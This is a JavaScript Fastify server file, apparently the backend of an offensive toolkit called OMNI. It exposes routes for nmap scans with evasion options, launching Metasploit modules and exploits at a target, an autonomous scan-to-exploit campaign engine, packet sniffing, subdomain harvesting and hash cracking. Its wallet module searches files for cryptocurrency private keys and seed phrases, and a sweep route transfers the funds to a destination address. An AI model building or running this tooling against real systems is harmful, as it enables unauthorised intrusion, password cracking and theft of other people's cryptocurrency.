    { id: 'comprehensive', name: 'Comprehensive Scan', desc: 'Full port scan + OS + services', cmd: 'nmap -sV -sC -O -p- --min-rate 5000 -T4 TARGET', time: '5-20 min', risk: 'medium' },
    { id: 'stealth', name: 'Stealth SYN Scan', desc: 'Fragmented, randomized, slow', cmd: 'nmap -sS -T2 -f --randomize-hosts TARGET', time: '10-30 min', risk: 'low' },
    { id: 'aggressive', name: 'Aggressive Scan', desc: 'All: OS, scripts, traceroute', cmd: 'nmap -A -T5 -p- TARGET', time: '10-30 min', risk: 'high' },
    { id: 'udp', name: 'UDP Scan', desc: 'UDP top 200 ports', cmd: 'nmap -sU -T4 --top-ports 200 TARGET', time: '5-15 min', risk: 'medium' },
    { id: 'vuln', name: 'Vulnerability Scan', desc: 'All vuln scripts (NSE)', cmd: 'nmap -sV --script=vuln TARGET', time: '10-20 min', risk: 'high' },
    { id: 'web', name: 'Web Scan', desc: 'HTTP/HTTPS services + scripts', cmd: 'nmap -p 80,443,8080,8443 --script=http-* TARGET', time: '3-10 min', risk: 'medium' },
    { id: 'smb', name: 'SMB Exploit Scan', desc: 'EternalBlue, SMB vulns', cmd: 'nmap -p 445 --script smb-vuln-* TARGET', time: '2-5 min', risk: 'high' },
    { id: 'firewall_bypass', name: 'Firewall Bypass', desc: 'Decoy + fragmentation evasion', cmd: 'nmap -f -D RND:10 -sS --source-port 53 TARGET', time: '5-15 min', risk: 'medium' },
    { id: 'os_detect', name: 'OS Detection', desc: 'Fingerprint OS + version', cmd: 'nmap -O --osscan-guess -sV -T4 TARGET', time: '2-5 min', risk: 'medium' },
    { id: 'network', name: 'Network Discovery', desc: 'Ping sweep + traceroute', cmd: 'nmap -sn --traceroute TARGET_RANGE', time: '1-3 min', risk: 'low' },
    { id: 'full_tcp', name: 'Full TCP Scan', desc: 'All 65535 TCP ports fast', cmd: 'nmap -sT -p- --min-rate 10000 TARGET', time: '10-30 min', risk: 'medium' },
  ]
}));

// NMAP: Get results file
fastify.get('/api/nmap/results/:id', async (req, reply) => {
  const entry = runningTools.get(req.params.id);
  if (!entry) return reply.code(404).send({ error: 'Run not found' });
  return { ok: true, id: req.params.id, stdout: entry.stdout, stderr: entry.stderr, exitCode: entry.exitCode, elapsed: Date.now() - entry.startTime };
});

// NMAP: Check if installed
fastify.get('/api/nmap/check', async () => {
  const installed = fs.existsSync(toolPaths.nmap);
  let version = null;
  if (installed) {
    try { version = execSync(`${toolPaths.nmap} --version`, { encoding: 'utf8', timeout: 5000 }).split('\n')[0]; } catch {}
  }
  return { ok: true, installed, path: toolPaths.nmap, version };
});

// ── L0p4Map Network Scanner Routes ─────────────────────────────────────
// Interfaces réseau locales
fastify.get('/api/l0p4/interfaces', async () => {
  const ifaces = l0p4map.getInterfaces();
  return { ok: true, interfaces: ifaces, defaultSubnet: l0p4map.getLocalSubnet(), gateway: ifaces.find(i => i.isDefault)?.gateway || null };
});

// Lancement découverte réseau (ARP + nmap -sn + fingerprint)
fastify.post('/api/l0p4/discover', async (req, reply) => {
  const { subnet, probePorts, ports, iface } = req.body || {};
  const target = subnet || l0p4map.getLocalSubnet(iface);
  if (!target) return reply.code(400).send({ error: 'Missing subnet — provide a CIDR or an interface' });
  if (l0p4map.state.running) return reply.code(409).send({ error: 'A discovery is already running' });
  try {
    const record = await l0p4map.discover(target, {
      probePorts: probePorts !== false,
      ports: ports || undefined,
      onProgress: (p) => broadcast({ type: 'l0p4-progress', ...p, subnet: target })
    });
    broadcast({ type: 'l0p4-done', id: record.id, count: record.hosts.length, subnet: target });
    return { ok: true, ...record };
  } catch (e) {
    return reply.code(500).send({ ok: false, error: e.message });
  }
});

// État courant de la découverte
fastify.get('/api/l0p4/state', async () => ({ ok: true, state: l0p4map.getState() }));

// Arret du scan en cours
fastify.post('/api/l0p4/stop', async () => l0p4map.stop());

// Historique des découvertes
fastify.get('/api/l0p4/history', async () => ({ ok: true, history: l0p4map.discoveryHistory }));

// Topologie hiérarchique (gateway -> intermédiaires -> clients)
fastify.get('/api/l0p4/topology', async (req) => {
  const subnet = (req.query || {}).subnet || l0p4map.state.subnet;
  const hosts = l0p4map.state.hosts || [];
  if (!hosts.length) return { ok: true, topology: null, message: 'Run a discovery first' };
  const gw = hosts[0] && hosts[0].gateway || (l0p4map.getInterfaces().find(i => i.isDefault)?.gateway);
  const topology = l0p4map.buildTopology(hosts, gw);
  return { ok: true, subnet, topology };
});

// Traceroute ICMP
fastify.post('/api/l0p4/traceroute', async (req, reply) => {
  const { ip } = req.body || {};
  if (!ip) return reply.code(400).send({ error: 'Missing ip' });
  const result = await l0p4map.traceroute(ip);
  return { ok: true, ...result };
});

// Lookup vendeur OUI
fastify.get('/api/l0p4/oui/:mac', async (req, reply) => {
  const vendor = l0p4map.getVendor(req.params.mac);
  return { ok: true, mac: req.params.mac, vendor };
});

// Attack Surface : nmap -sV -sC -O + corrélation CVE Metasploit
fastify.post('/api/l0p4/attack-surface', async (req, reply) => {
  const { ip, ports } = req.body || {};
  if (!ip) return reply.code(400).send({ error: 'Missing ip' });
  try {
    const result = await l0p4map.attackSurface(ip, { ports: ports || '1-1000', msfIndex });
    broadcast({ type: 'l0p4-attack-done', ip, count: result.hosts ? result.hosts.length : 0 });
    return { ok: true, ...result };
  } catch (e) {
    return reply.code(500).send({ ok: false, error: e.message });
  }
});

// ── Metasploit Index Routes ────────────────────────────────────────────
// Statistiques de l'index local
fastify.get('/api/msf/stats', async (req) => msfIndex.getStats((req.query || {}).refresh === '1'));

// Recherche de modules (q, type, service, rankMin, limit)
fastify.get('/api/msf/search', async (req) => {
  const q = (req.query || {}).q || '';
  const type = (req.query || {}).type || 'all';
  const service = (req.query || {}).service || '';
  const rankMin = parseInt((req.query || {}).rankMin || '0', 10);
  const limit = parseInt((req.query || {}).limit || '50', 10);
  return msfIndex.search(q, { type, service, rankMin, limit });
});

// Corrélation automatique service/version -> modules exploitables
fastify.get('/api/msf/service/:service', async (req) => {
  const version = (req.query || {}).version || '';
  return msfIndex.matchService(req.params.service, version);
});

// Corrélation liste de CVEs -> modules
fastify.post('/api/msf/match-cves', async (req) => {
  const { cves } = req.body || {};
  return msfIndex.matchCves(cves || []);
});

// Détail d'un module (fullname avec slashes, wildcard fastify)
fastify.get('/api/msf/module/*', async (req, reply) => {
  const fullname = req.params['*'];
  const mod = msfIndex.getModule(fullname);
  if (!mod) return reply.code(404).send({ error: 'Module not found: ' + fullname });
  return { ok: true, module: mod };
});

// Exécution d'un module avec streaming live
fastify.post('/api/msf/execute', async (req, reply) => {
  const { fullname, options } = req.body || {};
  if (!fullname) return reply.code(400).send({ error: 'Missing fullname' });
  const mod = msfIndex.getModule(fullname);
  if (!mod) return reply.code(404).send({ error: 'Module not found: ' + fullname });
  if (!fs.existsSync(toolPaths.msfconsole)) return reply.code(400).send({ error: 'msfconsole not installed' });
  try {
    const result = await msfIndex.execute(fullname, options || {}, (evt) => broadcast({ type: 'msf-event', ...evt, module: fullname }));
    return { ok: true, ...result };
  } catch (e) {
    return reply.code(500).send({ ok: false, error: e.message });
  }
});

// Liste des exécutions (live + historique)
fastify.get('/api/msf/runs', async () => ({ ok: true, runs: msfIndex.listRuns() }));

// Arrêt d'une exécution
fastify.post('/api/msf/stop/:id', async (req) => msfIndex.stopRun(req.params.id));

// ─── Exploit-DB routes (/api/exploit/*) ────────────────────────────────────
fastify.get('/api/exploit/status', async () => ({ ok: true, status: exploitDB.getStatus() }));

fastify.get('/api/exploit/search/cve', async (req) => {
  const cve = ((req.query || {}).cve || '').trim();
  if (!cve) return { error: 'Missing cve param' };
  return exploitDB.searchCVE(cve);
});

fastify.get('/api/exploit/search/tech', async (req) => {
  const tech = ((req.query || {}).tech || '').trim();
  const version = ((req.query || {}).version || '').trim();
  if (!tech) return { error: 'Missing tech param' };
  return exploitDB.searchByTech(tech, version);
});

fastify.post('/api/exploit/recommend', async (req) => {
  const { techStack = [], findings = [] } = req.body || {};
  return { ok: true, recommendations: await exploitDB.recommendExploits(techStack, findings) };
});

fastify.post('/api/exploit/msf/start', async (req) => {
  const started = await exploitDB.startMsfRPC();
  return { ok: true, started };
});

fastify.post('/api/exploit/run', async (req, reply) => {
  const body = req.body || {};
  const { target, ...exploitOpts } = body;
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  if (!fs.existsSync(toolPaths.msfconsole)) return reply.code(400).send({ error: 'msfconsole not installed' });
  try {
    const result = await exploitDB.runExploit(target, exploitOpts);
    return { ok: true, result };
  } catch (e) {
    return reply.code(500).send({ ok: false, error: e.message });
  }
});

// ─── Report Generator Pro XL (/api/reportpro/*) ────────────────────────────
fastify.get('/api/reportpro/env', async (req) => ({
  ok: true,
  env: reportPro.getEnv ? reportPro.getEnv() : { defaultCVSS: 'AV:N/AC:L/PR:N/UI:N/S:U', defaultCWE: 'CWE-200' }
}));

fastify.post('/api/reportpro/generate', async (req, reply) => {
  const { target, findings = [], opts = {} } = req.body || {};
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  if (!Array.isArray(findings) || findings.length === 0) return reply.code(400).send({ error: 'No findings provided' });
  try {
    const result = await reportPro.generate(target, findings, opts);
    return { ok: true, result };
  } catch (e) {
    return reply.code(500).send({ ok: false, error: e.message });
  }
});

fastify.post('/api/reportpro/preview', async (req) => {
  const sample = reportPro._enrichFinding
    ? reportPro._enrichFinding({ title: 'Sample Finding', tool: 'manual', description: 'Preview finding', evidence: 'sample', finding_type: 'unknown', severity_hint: 'high' }, 0)
    : null;
  return { ok: true, sample };
});

// ── NMAP Parse & Triage automatique ────────────────────────────────────
// Parse un fichier XML nmap et trie automatiquement par risque
fastify.post('/api/nmap/parse', async (req, reply) => {
  const { file, xml } = req.body || {};
  let xmlPath = file || '';
  if (xml && !xmlPath) {
    xmlPath = path.join(OUTPUT_DIR, 'nmap_parse_' + Date.now() + '.xml');
    fs.writeFileSync(xmlPath, xml);
  }
  if (!xmlPath || !fs.existsSync(xmlPath)) return reply.code(400).send({ error: 'Missing or invalid file/xml' });
  const parsed = l0p4map.parseNmapXml(xmlPath);
  return { ok: true, file: xmlPath, ...parsed };
});

// Analyse le dernier résultat nmap du dossier output (tri auto + corrélation MSF)
fastify.get('/api/nmap/analyze-last', async () => {
  let files = [];
  try { files = fs.readdirSync(OUTPUT_DIR).filter(f => f.endsWith('.xml') && f.startsWith('nmap_')); } catch (e) {}
  if (!files.length) return { ok: true, found: false, message: 'No nmap XML output found' };
  files.sort((a, b) => fs.statSync(path.join(OUTPUT_DIR, b)).mtimeMs - fs.statSync(path.join(OUTPUT_DIR, a)).mtimeMs);
  const xmlPath = path.join(OUTPUT_DIR, files[0]);
  const parsed = l0p4map.parseNmapXml(xmlPath);
  // Corrélation CVE via index Metasploit
  if (parsed.hosts) {
    for (const host of parsed.hosts) {
      for (const port of host.ports || []) {
        if (port.service && (port.version || port.product)) {
          const match = msfIndex.matchService(port.service, port.version || port.product);
          if (match && match.modules && match.modules.length) {
            port.vulns = match.modules.slice(0, 5).map(m => ({ cve: m.cves && m.cves.length ? m.cves[0] : null, module: m.fullname, name: m.name, rank: m.rank, rank_score: m.rank_score }));
          }
        }
      }
    }
  }
  return { ok: true, found: true, file: files[0], xmlPath, ...parsed };
});

// ── Attack Strategy Agent Routes ──────────────────────────────────────────

// Generate a strategy for a target
fastify.post('/api/strategy/generate', async (req, reply) => {
  const { target, profile } = req.body || {};
  if (!target) return reply.code(400).send({ error: 'Missing target' });
  try {
    const strategy = strategyAgent.generateStrategy(target, profile || {});
    broadcast({ type: 'strategy-generated', id: strategy.id, target, priority: strategy.priority });
    return { ok: true, strategy };
  } catch (e) { return reply.code(500).send({ ok: false, error: e.message }); }
});

// List all strategies
fastify.get('/api/strategy/list', async () => {
  return { ok: true, strategies: strategyAgent.listStrategies() };
});

// Get a specific strategy
fastify.get('/api/strategy/:id', async (req, reply) => {
  const s = strategyAgent.getStrategy(req.params.id);
  if (!s) return reply.code(404).send({ error: 'Strategy not found' });
  return { ok: true, strategy: s };
});

// Get NMAP command for a strategy type
fastify.get('/api/strategy/nmap/:type', async (req) => {
  const { target } = req.query;
  const result = strategyAgent.generateNmapStrategy(target || 'TARGET', req.params.type);
  return { ok: true, ...result };
});

// Download script from a strategy
fastify.get('/api/strategy/:id/script/:name', async (req, reply) => {
  const s = strategyAgent.getStrategy(req.params.id);
  if (!s || !s.scripts[req.params.name]) return reply.code(404).send({ error: 'Script not found' });
  const script = s.scripts[req.params.name];
  reply.header('Content-Type', 'text/x-shellscript');
  reply.header('Content-Disposition', `attachment; filename="${script.name}"`);
  return reply.send(script.content);
});

// Execute a phase script
fastify.post('/api/strategy/:id/execute-phase', async (req, reply) => {
  const { phase, dryRun } = req.body || {};
  const s = strategyAgent.getStrategy(req.params.id);
  if (!s) return reply.code(404).send({ error: 'Strategy not found' });
  const phaseData = s.phases.find(p => p.phase === phase);
  if (!phaseData) return reply.code(404).send({ error: 'Phase not found' });
  if (dryRun) return { ok: true, dryRun: true, phase: phaseData, commands: phaseData.steps.map(s => s.cmd) };
  // Execute first step of the phase via streaming
  const firstStep = phaseData.steps[0];
  if (!firstStep) return { ok: false, error: 'No steps in phase' };
  const parts = firstStep.cmd.split(' ');
  const tool = parts[0];
  const args = parts.slice(1);
  const result = runToolStream(tool, args, { timeout: 600000 });
  return { ok: true, toolRunId: result.id, step: firstStep };
});



// ── Campaign Engine Routes (Orchestration autonome multi-agents) ──────────
// Lance une campagne complète sur une cible : profilage → scan → exploit → rapport
fastify.post('/api/campaign/start', async (req, reply) => {
  const { target, objectives = [], options = {} } = req.body || {};
  if (!target || !target.trim()) return reply.code(400).send({ ok: false, error: 'Cible manquante' });
  const sanitized = sanitizeTarget(target);
  if (!sanitized) return reply.code(400).send({ ok: false, error: 'Cible invalide' });
  try {
    const res = campaignEngine.start(sanitized, { objectives, options });
    return { ok: true, ...res };
  } catch (e) {
    return reply.code(500).send({ ok: false, error: e.message });
  }
});

// Stop d'une campagne en cours
fastify.post('/api/campaign/stop', async (req, reply) => {
  const { id } = req.body || {};
  if (!id) return reply.code(400).send({ ok: false, error: 'id manquant' });
  return campaignEngine.stop(id);
});

// Statut d'une campagne (polling + récupération après refresh)
fastify.get('/api/campaign/status', async (req) => {
  const { id } = req.query;
  if (!id) return { ok: false, error: 'id manquant' };
  const s = campaignEngine.status(id);
  if (!s) return { ok: false, error: 'Campagne introuvable' };
  return { ok: true, ...s };
});

// Logs filtrés d'une campagne (pour préchargement après refresh)
fastify.get('/api/campaign/logs', async (req) => {
  const { id, limit = 100 } = req.query;
  if (!id) return { ok: false, error: 'id manquant' };
  const c = [...campaignEngine.campaigns.values()].find(c => c.id === id);
  if (!c) return { ok: false, error: 'Campagne introuvable' };
  return { ok: true, logs: c.logs.slice(-parseInt(limit)), findings: c.findings.slice(-50) };
});

// Liste des campagnes
fastify.get('/api/campaign/list', async () => ({ ok: true, campaigns: campaignEngine.list() }));

// Historique persistant
fastify.get('/api/campaign/history', async () => ({ ok: true, history: campaignEngine.history() }));

// Rapport consolidé d'une campagne
fastify.get('/api/campaign/report/:id', async (req, reply) => {
  const r = campaignEngine.report(req.params.id);
  if (!r) return reply.code(404).send({ ok: false, error: 'Campagne introuvable' });
  return { ok: true, ...r };
});

// Export du rapport (markdown / json / texte)
fastify.get('/api/campaign/report/:id/export', async (req, reply) => {
  const r = campaignEngine.report(req.params.id);
  if (!r) return reply.code(404).send({ ok: false, error: 'Campagne introuvable' });
  const format = (req.query.format || 'markdown').toLowerCase();
  let body = '';
  let mime = 'text/plain';
  if (format === 'json') {
    body = JSON.stringify(r.report, null, 2);
    mime = 'application/json';
  } else {
    const sev = { critical: 0, high: 1, medium: 2, low: 3, info: 4 };
    const find = [...r.report.findings].sort((a, b) => (sev[a.severity] ?? 9) - (sev[b.severity] ?? 9));
    body = `# Rapport OMNI Campaign — ${r.target}\n`;
    body += `\n**Statut :** ${r.status}\n**Durée :** ${r.durationMinutes ?? 'n/a'} min\n\n`;
    body += `## Résumé\n\n| Sévérité | Nombre |\n|----------|--------|\n`;
    body += `| Critical | ${r.report.critical} |\n| High | ${r.report.high} |\n| Medium | ${r.report.medium} |\n| Low | ${r.report.low} |\n| Info | ${r.report.info} |\n\n`;
    body += `\n## Findings (${find.length})\n\n`;
    for (const f of find) {
      body += `### [${f.severity.toUpperCase()}] ${f.title}\n\n`;
      if (f.detail) body += `**Détail :** ${f.detail}\n\n`;
      if (f.evidence) body += `**Evidence :**\n\`\`\`\n${f.evidence.slice(0, 1000)}\n\`\`\`\n\n`;
    }
    body += `\n## Phases exécutées\n\n`;
    for (const p of r.report.phases) body += `- **${p.name}** — ${p.status} (${p.agent}) — ${(p.duration / 1000).toFixed(1)}s\n`;
    body += `\n_Généré par OMNI Campaign Engine v9_`;
    mime = 'text/markdown';
  }
  reply.header('Content-Type', mime);
  reply.header('Content-Disposition', `attachment; filename="rapport_${r.id}.${format === 'json' ? 'json' : 'md'}"`);
  return reply.send(body);
});

// Registre et disponibilité des agents
fastify.get('/api/campaign/agents', async () => {
  const agents = availableAgents();
  return { ok: true, agents, registry: registry() };
});

// Playbooks disponibles (scripts senior par objectif)
fastify.get('/api/campaign/playbooks', async () => {
  const dir = path.join(ROOT, 'modules', 'playbooks');
  let playbooks = [];
  try {
    playbooks = fs.readdirSync(dir).filter(f => f.endsWith('.json')).map(f => {
      try { return { id: f.replace(/\.json$/, ''), ...JSON.parse(fs.readFileSync(path.join(dir, f), 'utf8')) }; } catch { return null; }
    }).filter(Boolean);
  } catch (e) { return { ok: false, error: e.message }; }
  return { ok: true, playbooks };
});

// Plan d'attaque détaillé d'une campagne (strategist output)
fastify.get('/api/campaign/plan/:id', async (req, reply) => {
  const c = [...campaignEngine.campaigns.values()].find(c => c.id === req.params.id);
  if (!c) return reply.code(404).send({ ok: false, error: 'Campagne introuvable' });
  return { ok: true, plan: c.plan };
});



// ── Packet Sniffer Routes (Capture de paquets) ─────────────────────────────
// Capacités de capture disponibles (tshark / tcpdump / docker / node)
fastify.get('/api/sniffer/interfaces', async () => {
  const ifaces = l0p4map.getInterfaces();
  const caps = sniffer.getCapabilities();
  return { ok: true, interfaces: ifaces, capabilities: caps, state: sniffer.getState(), stats: sniffer.getStats() };
});

// Démarrage de la capture (mode: auto|tshark|tcpdump|node)
fastify.post('/api/sniffer/start', async (req, reply) => {
  const { mode, iface, duration, filter, listenPort, upstream } = req.body || {};
  if (sniffer.getState().running) return reply.code(409).send({ ok: false, error: 'Capture already running — stop it first' });
  try {
    const res = await sniffer.startCapture({
      mode: mode || 'auto',
      iface: iface || 'any',
      duration: parseInt(duration) || 60,
      filter: filter || null,
      listenPort: parseInt(listenPort) || undefined,
      upstream: upstream || 'http://127.0.0.1:3000'
    });
    broadcast({ type: 'sniff-status', state: sniffer.getState(), stats: sniffer.getStats() });
    return { ok: true, ...res };
  } catch (e) {
    return reply.code(500).send({ ok: false, error: e.message });
  }
});

// Arrêt de la capture
fastify.post('/api/sniffer/stop', async () => {
  sniffer.stopCapture();
  broadcast({ type: 'sniff-status', state: sniffer.getState(), stats: sniffer.getStats() });
  return { ok: true, state: sniffer.getState() };
});

// État + stats courantes
fastify.get('/api/sniffer/status', async () => ({ ok: true, state: sniffer.getState(), stats: sniffer.getStats() }));
fastify.get('/api/sniffer/stats', async () => ({ ok: true, stats: sniffer.getStats() }));

// Derniers paquets / flux (polling GUI)
fastify.get('/api/sniffer/live', async (req) => { const packets = sniffer.getLive(parseInt(req.query.limit) || 200); return { ok: true, packets, live: packets, stats: sniffer.getStats(), flows: sniffer.getFlows(50) }; });
fastify.get('/api/sniffer/flows', async (req) => ({ ok: true, flows: sniffer.getFlows(parseInt(req.query.limit) || 200) }));

// Export JSON / TXT + historique des exports
fastify.get('/api/sniffer/export/:format', async (req) => sniffer.exportCapture(req.params.format === 'txt' ? 'txt' : 'json'));
fastify.get('/api/sniffer/history', async () => {
  const dir = path.join(OUTPUT_DIR, 'sniffer');
  if (!fs.existsSync(dir)) return { ok: true, files: [] };
  const files = fs.readdirSync(dir).filter(f => /^(capture|export)_/.test(f)).map(f => ({
    name: f, size: fs.statSync(path.join(dir, f)).size,
    mtime: fs.statSync(path.join(dir, f)).mtime.toISOString(),
    type: f.startsWith('export_') ? (f.endsWith('.txt') ? 'txt' : 'json') : 'pcap'
  })).sort((a, b) => new Date(b.mtime) - new Date(a.mtime));
  return { ok: true, files };
});

// ── Modules Inventory Route (vue Modules restaurée de la v1) ──────────────
fastify.get('/api/modules', async () => {
  const dir = path.join(ROOT, 'modules');
  const kinds = {};
  let mods = [];
  if (fs.existsSync(dir)) {
    mods = fs.readdirSync(dir).filter(f => f.endsWith('.js') && !f.endsWith('.min.js')).map(f => {
      const p = path.join(dir, f);
      const st = fs.statSync(p);
      const meta = { id: f.replace(/\.js$/, ''), file: f, size: st.size, mtime: st.mtime.toISOString(), name: f.replace(/\.js$/, ''), description: '', kind: 'module', export: null };
      try {
        const s = fs.readFileSync(p, 'utf8');
        const get = (re) => { const m = s.match(re); return m ? m[1].trim() : null; };
        const cm = s.match(/class\s+(\w+)/);
        meta.name = get(/^\s*(?:\/\/|#)\s*(?:name|title)\s*[\-:]\s*(.+)$/m) || (cm ? cm[1] : meta.name);
        meta.description = get(/^\s*(?:\/\/|#)\s*(?:desc|description)\s*[\-:]\s*(.+)$/m) || '';
        meta.kind = (get(/^\s*(?:\/\/|#)\s*(?:kind|category)\s*[\-:]\s*(.+)$/m) || 'module').toLowerCase();
        meta.export = (s.match(/module\.exports\s*=\s*(\w+)/) || [])[1] || null;
      } catch { /* noop */ }
      kinds[meta.kind] = (kinds[meta.kind] || 0) + 1;
      return meta;
    });
  }
  return { ok: true, count: mods.length, modules: mods, kinds };
});

// ── Subdomain Generator API Routes ────────────────────────────────────────────────────

// POST /api/subdomain/start — Start generation
fastify.post('/api/subdomain/start', async (req) => {
  const { domain, sources, depth, probeAlive, classifyInterest: classify } = req.body || {};
  if (!domain || !domain.trim()) return { error: 'Missing domain' };
  const cleanDomain = domain.trim().replace(/^https?:\/\//, '').replace(/\/.*$/, '');
  if (!/^[a-z0-9]([a-z0-9-]*[a-z0-9])?(\.[a-z0-9]([a-z0-9-]*[a-z0-9])?)+$/i.test(cleanDomain)) {
    return { error: 'Invalid domain format' };
  }
  try {
    const jobId = subdomainGen.startJob(cleanDomain, {
      sources: sources || {},
      depth: depth || 'basic',
      probeAlive: probeAlive !== false,
      classifyInterest: classify !== false
    });
    return { ok: true, jobId, domain: cleanDomain };
  } catch (e) { return { error: e.message }; }
});

// POST /api/subdomain/stop — Stop generation
fastify.post('/api/subdomain/stop', async (req) => {
  const { jobId } = req.body || {};
  if (!jobId) return { error: 'Missing jobId' };
  const ok = subdomainGen.stopJob(jobId);
  return { ok };
});

// GET /api/subdomain/status — Get job status
fastify.get('/api/subdomain/status', async (req) => {
  const { jobId } = req.query;
  if (!jobId) return { error: 'Missing jobId' };
  const status = subdomainGen.getJobStatus(jobId);
  if (!status) return { error: 'Job not found' };
  return { ok: true, ...status };
});

// GET /api/subdomain/results — Get job results
fastify.get('/api/subdomain/results', async (req) => {
  const { jobId, filter } = req.query;
  if (!jobId) return { error: 'Missing jobId' };
  const results = subdomainGen.getJobResults(jobId, filter || 'all');
  if (!results) return { error: 'Job not found' };
  return { ok: true, count: results.length, results };
});

// GET /api/subdomain/export/:format — Export results (txt/csv)
fastify.get('/api/subdomain/export/:format', async (req, reply) => {
  const { format } = req.params;
  const { jobId } = req.query;
  if (!jobId || !['txt', 'csv', 'json'].includes(format)) return reply.code(400).send({ error: 'Invalid params' });
  const filePath = subdomainGen.exportResults(jobId, format);
  if (!filePath) return reply.code(404).send({ error: 'Job not found' });
  const content = fs.readFileSync(filePath, 'utf8');
  const mime = format === 'csv' ? 'text/csv' : format === 'json' ? 'application/json' : 'text/plain';
  reply.header('Content-Type', mime);
  reply.header('Content-Disposition', `attachment; filename="subdomains_${path.basename(filePath)}"`);
  return reply.send(content);
});

// POST /api/subdomain/send-to-masscrack — Send to MassCrack
fastify.post('/api/subdomain/send-to-masscrack', async (req) => {
  const { jobId } = req.body || {};
  if (!jobId) return { error: 'Missing jobId' };
  const mcFile = subdomainGen.exportResults(jobId, 'masscrack');
  if (!mcFile) return { error: 'Job not found or no results' };
  const content = fs.readFileSync(mcFile, 'utf8');
  const targets = content.trim().split('\n').filter(Boolean);
  // Copy to uploads for MassCrack
  const destFile = path.join(UPLOAD_DIR, `mc_from_subdomain_${Date.now()}.txt`);
  fs.copyFileSync(mcFile, destFile);
  return { ok: true, path: destFile, count: targets.length };
});

// ── Legacy Subdomain Discovery Route ─────────────────────────────────────
fastify.post('/api/subdomain/discover', async (req) => {
  const { domain } = req.body || {};
  if (!domain) return { error: 'Missing domain' };
  const results = [];
  const common = ['www', 'mail', 'admin', 'blog', 'api', 'dev', 'test', 'portal', 'app', 'webmail', 'cpanel', 'vpn', 'remote', 'intranet', 'mysql', 'ftp', 'ssh', 'smtp', 'pop3', 'imap'];
  for (const sub of common.slice(0, 10)) {
    try {
      const ip = await new Promise((resolve) => {
        const proc = spawn('/usr/bin/dig', [`${sub}.${domain}`, 'A', '+short'], { timeout: 3000 });
        let out = '';
        proc.stdout.on('data', d => out += d.toString());
        proc.on('close', () => resolve(out.trim().split('\n')[0] || null));
      });
      if (ip) results.push({ subdomain: `${sub}.${domain}`, ip });
    } catch {}
  }
  return { ok: true, domain, results };
});

// ── Crypto Wallet Hunter API Routes ───────────────────────────────────────

// POST /api/wallet/scan — Scan file/directory for wallets
fastify.post('/api/wallet/scan', async (req, reply) => {
  const { path: scanPath, deepScan, chains } = req.body || {};
  if (!scanPath) return reply.code(400).send({ error: 'Missing scan path' });
  if (!fs.existsSync(scanPath)) return reply.code(400).send({ error: 'Path does not exist' });
  try {
    const results = await walletHunter.runScan(scanPath, { deepScan: deepScan !== false, chains: chains || ['btc', 'eth', 'sol', 'ltc', 'doge', 'xmr'] });
    broadcast({ type: 'wallet-scan-complete', scanId: results.scanId, summary: results.summary });
    return { ok: true, ...results };
  } catch (e) { return reply.code(500).send({ error: e.message }); }
});

// GET /api/wallet/status — Module status & recent scans
fastify.get('/api/wallet/status', async () => {
  const scans = walletHunter.listScans();
  const prices = await walletHunter.getPrices().catch(() => ({}));
  return { ok: true, scans: scans.slice(0, 20), prices, outputDir: walletHunter.outputDir };
});

// GET /api/wallet/prices — Live crypto prices
fastify.get('/api/wallet/prices', async () => {
  const prices = await walletHunter.getPrices();
  return { ok: true, prices };
});

// POST /api/wallet/check-balance — Check single address balance
fastify.post('/api/wallet/check-balance', async (req, reply) => {
  const { chain, address } = req.body || {};
  if (!chain || !address) return reply.code(400).send({ error: 'Missing chain or address' });
  try {
    const result = await walletHunter.verifier.checkAddress(chain, address);
    const tokens = chain === 'eth' ? await walletHunter.verifier.checkERC20Tokens(address) : [];
    return { ok: true, ...result, tokens };
  } catch (e) { return reply.code(500).send({ error: e.message }); }
});

// POST /api/wallet/verify-key — Verify private key + derive address
fastify.post('/api/wallet/verify-key', async (req, reply) => {
  const { key } = req.body || {};
  if (!key) return reply.code(400).send({ error: 'Missing key' });
  const hexKey = key.replace('0x', '');
  const valid = isValidPrivateKey(hexKey);
  const isWIF = /^[5KL][1-9A-HJ-NP-Za-km-z]{51}$/.test(key);
  let address = null;
  if (valid) address = deriveETHAddressFromPK(hexKey);
  return { ok: true, valid: valid || isWIF, isHexKey: valid, isWIF, derivedAddress: address };
});

// POST /api/wallet/validate-seed — Validate BIP39 seed phrase
fastify.post('/api/wallet/validate-seed', async (req, reply) => {
  const { phrase } = req.body || {};
  if (!phrase) return reply.code(400).send({ error: 'Missing phrase' });
  const result = validateSeedPhrase(phrase);
  return { ok: true, ...result };
});

// POST /api/wallet/sweep — Sweep private keys
fastify.post('/api/wallet/sweep', async (req, reply) => {
  const { keys, destination, dryRun } = req.body || {};
  if (!keys || !Array.isArray(keys) || keys.length === 0) return reply.code(400).send({ error: 'Missing keys array' });
  if (!destination && dryRun === false) return reply.code(400).send({ error: 'Missing destination address for live sweep' });
  try {
    const results = await walletHunter.sweepKeys(keys, destination, dryRun !== false);
    broadcast({ type: 'wallet-sweep-complete', results: results.filter(r => r.success) });
    return { ok: true, results };
  } catch (e) { return reply.code(500).send({ error: e.message }); }
});

// GET /api/wallet/export/:scanId/:format — Export results
fastify.get('/api/wallet/export/:scanId/:format', async (req, reply) => {
  const { scanId, format } = req.params;
  const report = walletHunter.getReport(scanId);
  if (!report) return reply.code(404).send({ error: 'Scan not found' });
  if (format === 'csv') {
    let csv = 'Chain,Address,Balance,ValueUSD,Source,Success\n';
    for (const v of (report.verified || [])) csv += `"${v.chain}","${v.address}",${v.balance ?? ''},${v.valueUsd ?? 0},"${v.source || ''}","${!!v.success}"\n`;
    return reply.type('text/csv').send(csv);
  }
  if (format === 'keys-csv') {
    let csv = 'Type,Key,Valid,DerivedAddress,Chain,File\n';
    for (const k of (report.validatedKeys || [])) csv += `"${k.type}","${k.value.substring(0, 20)}...","${k.valid}","${k.derivedAddress || ''}","${k.chain}","${k.file || ''}"\n`;
    return reply.type('text/csv').send(csv);
  }
  return reply.send(report);
});


// ── Hash Cracker Pro API Routes ────────────────────────────────────────

// POST /api/hash/identify — Identify hash format
fastify.post('/api/hash/identify', async (req) => {
  const { hash } = req.body || {};
  if (!hash) return { error: 'Missing hash' };
  const results = hashCracker.identifyHash(hash);
  return { ok: true, hash: hash.substring(0, 60), formats: results };
});

// POST /api/hash/import — Bulk hash import/identify
fastify.post('/api/hash/import', async (req) => {
  const { hashes } = req.body || {};
  if (!hashes) return { error: 'Missing hashes' };
  const result = hashCracker.importHashes(hashes);
  return { ok: true, ...result };
});

// POST /api/hash/john/start — Start John cracking session
